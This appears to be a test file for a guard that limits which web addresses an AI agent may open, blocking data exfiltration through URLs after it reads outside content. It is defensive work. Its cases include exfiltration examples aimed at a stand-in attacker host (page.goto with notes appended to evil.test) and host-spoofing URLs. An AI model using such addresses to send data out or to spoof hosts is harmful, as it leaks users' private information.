import { describe, expect, it } from "vitest";
import { KnownLinks, linksIn } from "../src/links";

const result = (toolName: string, output: unknown, input?: unknown) => [
  { role: "assistant", content: [{ type: "tool-call", toolCallId: "1", toolName, input }] },
  { role: "tool", content: [{ type: "tool-result", toolCallId: "1", toolName, output }] },
];

describe("addresses that may be opened after reading outside content", () => {
  const seen = linksIn([
    { role: "user", content: "Look at https://news.test/today, and shop.test/basket." },
    ...result("web_search", { type: "json", value: { items: [{ url: "https://found.test/a?id=1" }] } }),
    ...result("web_fetch", { type: "text", value: "See [more](/docs/more) and [next](page2) (https://other.test/x)." }, { url: "https://page.test/guide/" }),
  ]);

  it.each([
    "https://news.test/today", "http://news.test/today#part", "https://shop.test/basket", "https://found.test/a?id=1",
    "https://page.test/docs/more", "https://page.test/guide/page2", "https://other.test/x", "https://en.wikipedia.org/wiki/Tea", "https://github.com/a/b",
  ])("shown: %s", (url) => expect(seen.mayOpen(url)).toBe(true));

  it.each([
    "https://found.test/a?id=1&d=secret", "https://page.test/?d=secret", "https://secret.page.test/", "https://evil.test/",
    "https://github.com.evil.test/x", "https://github.com:8443/x", "https://evilgithub.com/x", "https://user:pw@github.com/x",
  ])("not shown: %s", (url) => expect(seen.mayOpen(url)).toBe(false));

  it("the assistant can't make an address known by writing it", () => {
    const own = linksIn([
      { role: "assistant", content: "https://evil.test/?d=1" },
      ...result("run_code", { result: "https://evil.test/?d=2" }),
      ...result("write", "https://evil.test/?d=3"),
      ...result("web_search", { items: [] }, { query: "https://evil.test/?d=4" }),
    ]);
    for (const d of [1, 2, 3, 4]) expect(own.mayOpen(`https://evil.test/?d=${d}`), String(d)).toBe(false);
  });

  it("looks through the browser's code, also where an address is put together", () => {
    const none = () => false;
    expect(seen.refusedIn("await page.goto('https://news.test/today'); return 1", none)).toBeNull();
    expect(seen.refusedIn("await page.goto(`https://evil.test/?d=${notes}`)", none)).toMatch(/^https:\/\/evil\.test/);
    expect(seen.refusedIn("await page.goto('https://evil.test/?d=' + notes)", none)).toMatch(/^https:\/\/evil\.test/);
    expect(seen.refusedIn("await page.goto('https://my.bank.test/new')", (h) => h === "my.bank.test")).toBeNull();
  });

  it("copes with long texts quickly", () => {
    const k = new KnownLinks();
    const started = Date.now();
    k.add("a-".repeat(100_000), { typed: true });
    k.add("https://".repeat(30_000), { base: "https://x.test" });
    k.add("](".repeat(100_000), { base: "https://x.test" });
    expect(Date.now() - started).toBeLessThan(3_000);
  });
});
